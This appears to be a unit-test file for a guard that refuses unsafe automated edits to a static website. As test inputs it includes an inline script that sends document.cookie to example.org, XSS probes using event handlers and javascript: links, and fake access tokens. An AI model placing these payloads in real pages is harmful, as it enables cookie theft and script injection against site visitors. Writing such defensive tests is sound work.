"""Tests for the check in issue_steps.py: what an issue may change and what
is refused. Each test builds a small site in a temporary git repo, changes
it and runs check_change().

Run: python -m unittest discover -s .github/scripts -p "test_*.py"
"""
import pathlib
import subprocess
import tempfile
import unittest

import issue_steps

PAGE = '''<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>test</title>
<link rel="stylesheet" href="css/site.css">
<script src="js/counter.js" defer></script>
</head>
<body>
<p class="mit">with lambda</p>
<a href="rider.html">rider</a> <a href="https://example.org/">elsewhere</a>
<button onclick="window.print()">print</button>
<script>
var x = 1;
</script>
</body>
</html>
'''
CSS = '@font-face { font-family: "A"; src: url("../fonts/a.woff2"); }\nbody { margin: 0; background-image: url("data:image/svg+xml,%3Csvg xmlns=\'http://www.w3.org/2000/svg\'%3E%3C/svg%3E"); }\n'


class Check(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = pathlib.Path(self.tmp.name)
        self.write('site/index.html', PAGE)
        self.write('site/rider.html', PAGE)
        self.write('site/css/site.css', CSS)
        self.write('site/js/counter.js', '// counter\n')
        self.write('README.md', 'readme\n')
        self.git('init', '-q', '-b', 'main')
        self.git('add', '-A')
        self.git('-c', 'user.name=t', '-c', 'user.email=t@example.org', 'commit', '-q', '-m', 'start')
        self.old_root = issue_steps.ROOT
        issue_steps.ROOT = self.root

    def tearDown(self):
        issue_steps.ROOT = self.old_root
        self.tmp.cleanup()

    def git(self, *args):
        subprocess.run(('git',) + args, cwd=self.root, check=True, capture_output=True)

    def write(self, path, text):
        f = self.root / path
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_bytes(text.encode('utf-8'))

    def edit(self, path, old, new):
        text = (self.root / path).read_bytes().decode('utf-8')
        self.assertEqual(text.count(old), 1, 'the test replaces a text that is not there exactly once')
        self.write(path, text.replace(old, new))

    def refused(self, part):
        with self.assertRaises(issue_steps.Refused) as c:
            issue_steps.check_change()
        self.assertIn(part, str(c.exception))

    # what goes through

    def test_no_change(self):
        self.assertEqual(issue_steps.check_change(), [])

    def test_text_change(self):
        self.edit('site/index.html', 'with lambda', 'with maneki nekoč and lambda')
        self.assertEqual(issue_steps.check_change(), ['site/index.html'])

    def test_css_change(self):
        self.edit('site/css/site.css', 'margin: 0', 'margin: 1px')
        self.assertEqual(issue_steps.check_change(), ['site/css/site.css'])

    def test_new_page_with_the_counter(self):
        self.write('site/factsheet.html', PAGE.replace('<script>\nvar x = 1;\n</script>\n', '').replace(' onclick="window.print()"', ''))
        self.assertEqual(issue_steps.check_change(), ['site/factsheet.html'])

    def test_new_link_to_another_site(self):
        self.edit('site/index.html', '<a href="rider.html">', '<a href="https://tickets.example.org/x">tickets</a> <a href="rider.html">')
        self.assertEqual(issue_steps.check_change(), ['site/index.html'])

    def test_work_folder_is_ignored(self):
        self.write('.issue/answer.md', 'done')
        self.assertEqual(issue_steps.check_change(), [])

    # what is refused

    def test_script_file(self):
        self.write('site/js/counter.js', '// other\n')
        self.refused('site/js/counter.js was changed')

    def test_file_outside_the_site(self):
        self.write('README.md', 'other\n')
        self.refused('README.md was changed')

    def test_workflow(self):
        self.write('.github/workflows/x.yml', 'on: push\n')
        self.refused('.github/workflows/x.yml was changed')

    def test_new_file_that_is_no_page(self):
        self.write('site/press/x.svg', '<svg/>')
        self.refused('site/press/x.svg was changed')

    def test_page_in_a_subfolder(self):
        self.write('site/js/x.html', PAGE)
        self.refused('site/js/x.html was changed')

    def test_deleted_page(self):
        (self.root / 'site/rider.html').unlink()
        self.edit('site/index.html', '<a href="rider.html">rider</a> ', '')
        self.refused('site/rider.html was deleted')

    def test_new_inline_script(self):
        self.edit('site/index.html', '</body>', '<script>fetch("https://example.org/" + document.cookie)</script>\n</body>')
        self.refused('inline script')

    def test_changed_inline_script(self):
        self.edit('site/index.html', 'var x = 1;', 'var x = 2;')
        self.refused('inline script')

    def test_new_event_handler(self):
        self.edit('site/index.html', '<p class="mit">', '<p class="mit" onmouseover="alert(1)">')
        self.refused('event handler')

    def test_javascript_address(self):
        self.edit('site/index.html', '<a href="rider.html">', '<a href="javascript:alert(1)">x</a> <a href="rider.html">')
        self.refused('event handler or script address')

    def test_meta_refresh(self):
        self.edit('site/index.html', '<title>', '<meta http-equiv="refresh" content="0;url=https://example.org/"><title>')
        self.refused('event handler')

    def test_image_from_another_server(self):
        self.edit('site/index.html', '<p class="mit">', '<img src="https://example.org/a.jpg" alt=""><p class="mit">')
        self.refused('from another server')

    def test_protocol_relative_image(self):
        self.edit('site/index.html', '<p class="mit">', '<img src="//example.org/a.jpg" alt=""><p class="mit">')
        self.refused('from another server')

    def test_stylesheet_from_another_server(self):
        self.edit('site/index.html', '<title>', '<link rel="stylesheet" href="https://example.org/a.css"><title>')
        self.refused('from another server')

    def test_script_from_another_server(self):
        self.edit('site/index.html', '<title>', '<script src="https://example.org/a.js"></script><title>')
        self.refused('from another server')

    def test_new_local_script(self):
        page = PAGE.replace('<script>\nvar x = 1;\n</script>\n', '').replace(' onclick="window.print()"', '')
        self.write('site/x.html', page.replace('js/counter.js', 'js/other.js'))
        self.refused('a new <script>')

    def test_new_frame(self):
        self.edit('site/index.html', '<p class="mit">', '<iframe src="rider.html"></iframe><p class="mit">')
        self.refused('a new <iframe>')

    def test_base_tag(self):
        self.edit('site/index.html', '<title>', '<base href="rider.html"><title>')
        self.refused('<base>')

    def test_style_attribute_that_loads(self):
        self.edit('site/index.html', '<p class="mit">', '<p class="mit" style="background:url(https://example.org/a.png)">')
        self.refused('style would load')

    def test_css_from_another_server(self):
        self.edit('site/css/site.css', 'margin: 0', 'margin: 0; background: url( "https://example.org/a.png" )')
        self.refused('site/css/site.css would load')

    def test_css_import(self):
        self.write('site/css/site.css', '@import "other.css";\n' + CSS)
        self.refused('site/css/site.css would load')

    def test_link_to_a_missing_file(self):
        self.edit('site/index.html', '<a href="rider.html">', '<a href="factsheet.html">x</a> <a href="rider.html">')
        self.refused('points to a file that is not in the site')

    def test_token_in_a_page(self):
        self.edit('site/index.html', 'with lambda', 'with sk-ant-oat01-abcdefghijklmnopqrstuvwxyz')
        self.refused('access token')

    def test_broken_page(self):
        self.write('site/index.html', '<p>only this</p>\n')
        self.refused('not a complete page')

    def test_token_in_the_answer(self):
        self.old_work = issue_steps.WORK
        issue_steps.WORK = self.root / '.issue'
        try:
            self.write('.issue/answer.md', 'here: ghp_abcdefghijklmnopqrstuvwxyz0123456789')
            self.assertEqual(issue_steps.answer(), ('', True))
            self.write('.issue/answer.md', 'changed the date.')
            self.assertEqual(issue_steps.answer(), ('changed the date.', False))
        finally:
            issue_steps.WORK = self.old_work


if __name__ == '__main__':
    unittest.main()
